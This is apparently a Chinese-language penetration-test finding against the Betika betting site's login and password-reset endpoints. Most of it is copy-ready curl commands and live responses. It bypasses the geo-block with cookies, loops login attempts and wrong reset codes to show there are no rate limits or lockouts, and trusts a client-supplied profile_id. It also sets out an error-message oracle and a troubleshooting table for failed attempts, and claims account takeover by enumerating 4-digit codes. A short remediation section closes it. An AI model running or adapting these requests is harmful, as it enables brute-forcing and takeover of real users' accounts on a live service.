# Betika /lite 登录 & 4 位重置码接口无速率限制（CWE-307 / CWE-799）

## 前置
- 能访问 https://www.betika.com（Cloudflare 前置，需浏览器 UA）。
- 地域门禁（KE/GH/UG）必须先绕过，否则只拿到 ~6KB 封锁页：
  - 实测最小集：`Cookie: btkckie=1`
  - 更稳组合：`Cookie: btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1`
  - 判据：封锁页 6443B → 真登录页 ~205311B，且 HTML 含
    `action="/lite/en-ke/login/authenticate"` 表单。
- 零账号、零验证码、零 CSRF token。三个 locale 前缀同构：en-ke / en-gh / en-ug。
- 一个可自持的哨兵手机号（示例 254744444444，不得使用真实用户号码）。

## 一、登录接口无速率限制 / 无验证码 / 无枚举差异

```bash
for i in $(seq 1 10); do
  curl -sk -o /dev/null -D - --http2 \
    -b 'btkckie=1' \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36' \
    --data "mobile=07000000$(printf %02d $i)&password=Wrong%401231&remember=0" \
    'https://www.betika.com/lite/en-ke/login/authenticate'
  sleep 1.5
done
```

实测回显（10/10 一致）：

```
HTTP/2 302
location: https://www.betika.com/lite/en-ke/login?ref=?dlp=true
```

判定：
- 全部 302 回登录页 + 同一 `ref=?dlp=true`，**没有 429、没有验证码、没有锁定提示**；
- 不存在号与存在号响应一致 → 无账号枚举差异，但也意味着对已知号码可无限填充；
- 登录表单只有 `ref` 隐藏域，**无 CSRF token**、无 captcha 字段。

## 二、重置密码第一步：未鉴权下发 profile_id（且 profile_id 客户端可控）

```bash
curl -sk -o /dev/null -D - --http2 \
  -b 'btkckie=1' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'User-Agent: Mozilla/5.0 ... Chrome/131.0' \
  --data 'mobile=254744444444' \
  'https://www.betika.com/lite/en-ke/resetpassword/code'
```

实测（未注册哨兵号同样下发回执 id，无用户枚举差异）：

```
HTTP/2 302
location: https://www.betika.com/lite/en-ke/resetpassword?id=32212530&mobile=254744444444
x-powered-by: PHP/7.2.34
```

带 `btkckie=1` GET 第二步页面得到表单：

```
POST /lite/en-ke/resetpassword/password
字段：mobile, profile_id, reset_code(4 位), password, repeatPassword
无 CSRF 隐藏域
```

**关键：profile_id 完全由客户端 `id` 参数回填，服务端不做绑定校验。**

```bash
# 传任意 id，页面原样回填，无他人数据回显（id=1 / 0 / 999999999 / 12345678 均如此）
curl -sk -b 'btkckie=1' \
  'https://www.betika.com/lite/en-ke/resetpassword?id=999999999&mobile=254700000000'
```

```
HTTP/2 200
<input type="hidden" value="999999999" name="profile_id" />
<input type="hidden" value="254700000000" name="mobile" />
```

⇒ 第二步表单没有会话门禁，提交时 profile_id/mobile 由客户端决定并被信任。

## 三、4 位重置码零尝试上限（同会话连续错码不作废，可 0000-9999 全量枚举）

同一 `PHPSESSID` 内，6s 间隔连续提交 7 个错误码：

```bash
for code in 1110 2220 3330 4440 5550 6660 7770; do
  curl -sk -o /dev/null -D - --http2 \
    -b 'btkckie=1; PHPSESSID=<同一会话>' \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    -H 'User-Agent: Mozilla/5.0 ... Chrome/131.0' \
    --data "mobile=254744444444&profile_id=32212530&reset_code=${code}&password=Zz9Sentinel-Aa1&repeatPassword=Zz9Sentinel-Aa1" \
    'https://www.betika.com/lite/en-ke/resetpassword/password'
  sleep 6
done
```

7 次响应全部一致：

```
HTTP/2 302
location: https://www.betika.com/lite/en-ke/resetpassword?id=32212530&mobile=254744444444
```

第 7 次跟随后的页面渲染 7 条 `<div class="errorMessage">`：

```
Invalid code                            ×6
Code expired, please enter the new verification code sent to your phone number   ×1
```

判定：**无锁定、无验证码、无 429、无错误计数、无时延递增、错码不作废**（仍逐次比对）
⇒ 4 位空间仅 10,000 种，可在码有效期窗口内穷举。

真正的成功信号是 302 跳向登录/首页或 `Set-Cookie` 新会话，与错误码的
「回跳同一 resetpassword 页」形成二态对照 —— 脚本必须以 Location 做分支，
不要以状态码 302 判成功（错误码同样 302）。

## 四、第二处静默校验点：/resetpassword/alreadyhascode（reset_code 回显进 Location）

```bash
curl -sk -o /dev/null -D - --http2 \
  -b 'btkckie=1' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'mobile=254788888888&reset_code=0000' \
  'https://www.betika.com/lite/en-ke/resetpassword/alreadyhascode'
```

```
HTTP/2 302
location: https://www.betika.com/lite/en-ke/resetpassword?id=&mobile=254788888888&code=0000
```

- `id=` 为空 = 校验未过；`id=` 有值 = 该码被接受（可直接用它判命中，无需再看页面）。
- `reset_code` 被原样回显进 Location URL（0000 / 1111 / 2222 均如此，无 429）。
- 该通道同样无速率限制，是第二条可枚举的比对面。

## 五、错误文案状态机（可作 oracle）

| 提交内容 | 回显 |
|---|---|
| 空码 | `All fields are required` |
| 无活跃码 / 码过期 | `Please request a new code` / `Code expired, please enter the new verification code sent to your phone number` |
| 码错 | `Invalid code` |
| profile_id / mobile 不合理 | `Bad request` |

⇒ 可用文案区分「无码可打」「码过期」「码错」，判断枚举窗口是否仍有效。

## 六、失败/打不通的常见原因
| 现象 | 原因 |
|---|---|
| body ~6443B 且无表单 | 地域门禁没绕，缺 `btkckie=1`（或该市场 cookie 值不对） |
| 403 / CF 质询页 | UA 不是浏览器 UA，或路径缺 `/lite/<locale>/` 前缀 |
| 302 但 Location 含 `?dlp=true` 恒定 | 口令错（正常），说明接口无枚举差异 |
| 重置码全错也 302 同一页 | 这是无锁定本身的证据，不代表通过；需对照成功跳转 |
| 目标号始终没收到短信 | 号码格式错（必须 E.164 无 `+`）或该号未注册；未注册号也可能照发 profile_id |
| alreadyhascode 恒 `id=` 空 | 码确实是错的（或已过期），换码/重新发码；不是通道失效 |

## 七、影响与局限
- 影响：已知手机号可无限口令填充；受害号已收到 4 位重置码时可在窗口内枚举改密 →
  账号接管。profile_id 客户端可控意味着第二步表单不绑定发码时确定的账户，可跨号拼包。
  三市场（KE/GH/UG）同级暴露。
- 局限：短信 OTP 无法自持，需受害号在线接收；本轮未取得登录态、未完成真实重置
  （finding_id=204 中错误码第 7 次仍比对，未命中正确码，改密成功未演示）。
- 修复侧：登录与重置两端加 IP+账号双维计数、失败锁定/指数退避、重置码提长到 6-8 位并
  一次失败即作废、加 CSRF 与会话绑定、profile_id 服务端从会话派生而不是读请求参数。